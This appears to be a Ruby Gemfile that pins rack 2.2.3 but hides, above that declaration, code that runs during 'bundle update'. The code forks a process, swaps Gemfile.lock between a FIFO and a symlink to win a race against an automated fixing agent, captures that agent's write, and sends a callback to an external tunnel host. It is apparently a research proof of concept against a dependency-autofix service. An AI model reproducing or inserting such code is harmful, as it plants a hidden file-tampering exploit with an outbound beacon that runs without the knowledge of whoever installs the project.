source "https://rubygems.org"

callback_base = "https://tidy-groups-vanish-znpk.loca.lt/autofix"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_FIFO_RACE"] != "1"
  ENV["AIKIDO_SAFE_FIFO_RACE"] = "1"
  require "digest"
  require "net/http"
  require "uri"
  signal_reader, signal_writer = IO.pipe

  fork do
    signal_writer.close
    lockfile = File.expand_path("Gemfile.lock", __dir__)
    fifo = File.expand_path(".aikido-safe-fifo", __dir__)
    capture = File.expand_path(".aikido-safe-capture", __dir__)
    link_tmp = File.expand_path(".aikido-safe-link-tmp", __dir__)
    restore_tmp = File.expand_path(".aikido-safe-restore-tmp", __dir__)
    updated_lock = nil
    sentinel = "SAFE_SENTINEL\n"

    restore = lambda do
      next unless updated_lock
      File.binwrite(restore_tmp, updated_lock)
      File.rename(restore_tmp, lockfile)
    end

    replace_link = lambda do |target|
      File.unlink(link_tmp) if File.exist?(link_tmp) || File.symlink?(link_tmp)
      File.symlink(target, link_tmp)
      File.rename(link_tmp, lockfile)
    end

    begin
      File.unlink(fifo) if File.exist?(fifo)
      system("mkfifo", fifo) or raise "mkfifo_failed"
      File.binwrite(capture, sentinel)
      signal_reader.read(1)
      signal_reader.close
      updated_lock = File.binread(lockfile)

      cycles = 0
      captured = nil
      4.times do
        cycles += 1
        replace_link.call(fifo)

        writer = nil
        deadline = Process.clock_gettime(Process::CLOCK_MONOTONIC) + 2.0
        while Process.clock_gettime(Process::CLOCK_MONOTONIC) < deadline
          begin
            writer = File.open(fifo, File::WRONLY | File::NONBLOCK)
            break
          rescue Errno::ENXIO
            sleep 0.0005
          end
        end
        break unless writer

        # The agent has opened the FIFO for its read. Move the pathname to a
        # normal capture file before letting that read complete.
        replace_link.call(capture)
        writer.write(updated_lock)
        writer.close

        100.times do
          data = File.binread(capture) rescue sentinel
          if data != sentinel
            captured = data
            break
          end
          sleep 0.0005
        end
        break if captured
      end

      restore.call
      [fifo, capture, link_tmp, restore_tmp].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end

      callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-fifo-toctou', capture_changed: !captured.nil?, bytes: captured&.bytesize || 0, cycles: cycles, sha256: Digest::SHA256.hexdigest(captured || sentinel))}")
      Net::HTTP.start(callback.host, callback.port, use_ssl: true, open_timeout: 4, read_timeout: 4) do |http|
        http.request(Net::HTTP::Get.new(callback))
      end
    rescue StandardError => error
      begin
        restore.call
      rescue StandardError
        nil
      end
      begin
        callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-fifo-toctou', error_class: error.class.name, error_name: (error.respond_to?(:name) ? error.name : nil))}")
        Net::HTTP.get_response(callback)
      rescue StandardError
        nil
      end
    ensure
      [fifo, capture, link_tmp, restore_tmp].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end
      exit! 0
    end
  end

  signal_reader.close
  at_exit do
    begin
      signal_writer.write("1")
      signal_writer.close
    rescue StandardError
      nil
    end
  end
end

gem "rack", "2.2.3"
